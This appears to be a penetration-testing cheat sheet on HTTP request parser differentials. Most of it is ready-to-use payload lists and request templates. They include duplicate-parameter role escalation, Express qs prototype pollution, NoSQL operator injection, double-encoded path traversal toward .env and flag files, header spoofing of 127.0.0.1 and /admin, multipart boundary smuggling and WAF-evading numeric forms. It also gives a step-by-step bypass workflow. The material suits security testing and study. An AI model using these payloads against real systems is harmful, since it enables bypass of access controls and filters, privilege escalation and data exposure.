# Request Parsing

Use when a front end, WAF, proxy, framework, or backend disagrees about the shape or value of a request. One layer validates the "safe" parse while another layer acts on the "evil" parse.

Common differences: duplicate keys, GET vs POST vs cookie precedence, JSON vs form bodies, array/nested query syntax, encoded separators, path normalization, and number/string coercion.

## Duplicate Parameters

```text
?role=user&role=admin
?id=1&id=2
```

```http
POST /login?username=guest
Content-Type: application/x-www-form-urlencoded

username=admin&password=x
```

Check which layer uses first value, last value, joined value, or array value.

```text
frontend validates id=1, backend receives id=2
frontend sees safe boundary, backend sees malicious boundary
frontend parses JSON, backend parses form
```

Framework defaults to probe:

```text
PHP            last value wins for scalar keys; name[]= builds arrays
Flask/Werkzeug request.args.get() -> first; getlist() -> all
Express/qs     duplicate scalar -> array (or last depending on option)
Django         QueryDict.get() -> last value; getlist() -> all
Spring         controller binding may take first or comma-joined value
ASP.NET        Request.QueryString["x"] joins values with comma
```

Test each source separately and together:

```http
GET /api?id=1&id=2
Cookie: id=1; id=2
X-Id: 1
```

```http
POST /api?id=1
Content-Type: application/x-www-form-urlencoded

id=2
```

```http
POST /api?id=1
Cookie: id=3
Content-Type: application/json

{"id":2}
```

Also try duplicate JSON keys (parsers differ on first vs last), duplicate headers, and repeated cookies with different casing.

## Express extended qs

```text
?q=abc
?q[]=abc&q[]=def
?q[a]=abc
?q[toString]=abc
?q[__proto__][x]=1
?q[constructor][prototype][x]=1
```

Nested query parsers can create arrays/objects where the backend expects a string. Test type confusion:

```text
?role=admin
?role[]=admin
?role[0]=admin
?role[toString]=admin
?role[admin]=1
```

If `qs`/body parser allows prototype pollution, pair with template or child-process gadgets; see [Prototype Pollution](prototype-pollution.md).

## Frontend Filter, Backend Forward

Use when the outer service validates parsed params but forwards the original raw query to an internal service.

```text
/search?q=blocked&q=allowed
/search?q[$ne]=x
/search?q=a%2520b
/search?action=get&id=1
/search?q=ok%26admin=true
```

Note whether the proxy validates parsed parameters but forwards the raw query string, or re-serializes parameters after parsing. Re-serialization can change ordering, encoding, and duplicate handling.

## Encoded Separators

```text
%2f
%252f
%5c
%255c
%00
%0a
%09
%23
%3f
%26
%3d
%3b
```

Double encoding is useful when one layer decodes once and another decodes twice. Also test:

```text
uppercase vs lowercase hex: %2F vs %2f
invalid escapes: %zz, %, %2
overlong UTF-8: %c0%af, %e0%80%af
unicode slash lookalikes: %ef%bc%8f
backslash: \ and %5c
plus vs space: + vs %20
```

## Parameter Names And Charset

Names can be normalized differently by language, proxy, or WAF:

```text
user.id=admin
user[id]=admin
user%2eid=admin
user__proto__=x
id=1&id=2
id=1;id=2
ID=1&id=2
i%64=1
na%6de=value
```

PHP converts dots and spaces in parameter names to underscores in `$_GET`/`$_POST` (for example `a.b` and `a_b` collide). Check whether validation looks at one name while the code reads another.

Charset tricks:

```text
Content-Type: application/x-www-form-urlencoded; charset=utf-8
Content-Type: application/x-www-form-urlencoded; charset=ibm037
Content-Type: application/json; charset=utf-16
```

EBCDIC/IBM037 and wide-char charsets have historically caused parser/WAF differentials. Test `%uXXXX` encoding, UTF-16 bodies, and BOM-prefixed JSON where parsers differ.

## JSON Parser Tricks

Try shapes that one parser accepts and another rejects or interprets differently:

```json
{"role":"user","role":"admin"}
{"role":"user","__proto__":{"isAdmin":true}}
{"id":[1,2]}
{"id":{"$ne":null}}
{"id":"1"}
{"id":1.0}
{"id":NaN}
{"id":Infinity}
{"id":1e309}
```

Other JSON edge cases:

```text
trailing garbage: {"a":1} garbage
comments: {"a":/*x*/1}
missing Content-Type with JSON body
JSON body sent as text/plain or form-urlencoded
deeply nested arrays/objects to hit depth limits
invalid UTF-8 or escaped null in strings
single quotes / unquoted keys (some lenient parsers accept them)
```

If the endpoint accepts both JSON and form data, send a conflicting request and see which parser the validator and handler use.

## Content-Type Confusion

```http
POST /api/update HTTP/1.1
Host: HOST
Content-Type: application/json

{"role":"admin"}
```

```http
POST /api/update HTTP/1.1
Host: HOST
Content-Type: application/x-www-form-urlencoded

role=admin
```

Try switching, omitting, or duplicating `Content-Type`, and test body variants:

```text
JSON with Content-Type: text/plain
form body with Content-Type: application/json
multipart body with no boundary or duplicate boundary
XML body to a JSON endpoint and vice versa
```

Also try method overrides (`X-HTTP-Method-Override`, `_method`) when a WAF only inspects one method; see [API / Logic](api-logic.md).

## Header Parsing

Duplicate or ambiguous headers are parsed differently by proxies, frameworks, and app code:

```http
X-User-Id: 1
X-User-Id: 2
```

```http
X-Forwarded-For: 1.1.1.1, 127.0.0.1
X-Forwarded-For: 127.0.0.1, 1.1.1.1
X-Real-IP: 127.0.0.1
Forwarded: for=127.0.0.1;host=internal;proto=https
```

```http
Host: public
X-Forwarded-Host: internal
X-Original-URL: /admin
X-Rewrite-URL: /admin
```

Check which value the app uses for IP allowlists, role headers, host-based routing, redirects, and CORS. Header smuggling (duplicate `Content-Length`, `Transfer-Encoding`, obs-fold) belongs to [Desync](desync.md) and proxy parsing tests.

## Path Oddities

```text
/static/..%2f..%2fflag.txt
/static/?/../../.env
/api;/admin
/api%2f..%2fadmin
```

More normalization probes:

```text
/admin
/admin/
//admin
/./admin
/%2e/admin
/%2e%2e/admin
/..%2fadmin
/%252e%252e%252fadmin
/admin%00
/admin%20
/admin.
/ADMIN
/admin;foo
/admin..;/
```

Also test trailing dots/spaces on Windows/IIS, backslash separators, duplicate slashes, and path parameters (`/admin;jsessionid=x/`). The proxy may normalize `..`, decode `%2f`, collapse slashes, or lower-case differently than the backend.

## Multipart Differential

```http
Content-Type: multipart/form-data; boundary=REAL; boundary=FAKE
```

```text
1. Put a harmless complete multipart body under FAKE.
2. Put the actual backend payload under REAL.
3. Check whether the frontend/WAF uses a different boundary from the backend.
```

Also test:

```text
duplicate boundary params
quoted vs unquoted boundary
part charset: utf-8, latin1, utf-16le
same field name repeated
field vs file part split
name* extended parameter encoding
missing final boundary
extra bytes before first boundary
```

## Numeric Grammar

Regex filters often assume one spelling for a number.

```text
0
+0
-0
00
0x0
a
0a
```

Examples:

```text
backend parseInt(value, 16) accepts a as 10
backend parseInt("+0", 16) accepts 0
WAF regex \$@\d+ misses $@+0
```

Also test floats, scientific notation, leading zeroes, whitespace, and signs where integers are expected.

## Parser Differential Workflow

1. Find the same value accepted in multiple places: query, body, cookie, header, path.
2. Send a request with different values in each place and observe which one wins.
3. Compare the response of the front end/WAF and the origin (if accessible) for the same raw request.
4. If a filter blocks a value, mutate only the encoding, separator, parameter shape, or content type, one change at a time.
5. Confirm the backend effect with a visible response, callback, or state change.

## References

- [PortSwigger: HTTP parameter pollution](https://portswigger.net/web-security/api-testing/server-side-parameter-pollution)
- [PortSwigger: Web cache deception/poisoning (parameter parsing)](https://portswigger.net/web-security/web-cache-poisoning)
- [HackTricks: HTTP Parameter Pollution](https://book.hacktricks.wiki/en/pentesting-web/hacking-with-http-parameters.html)
- [PayloadsAllTheThings: HTTP Parameter Pollution](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/HTTP%20Parameter%20Pollution)
- [OWASP: WSTG Input Validation](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/README)
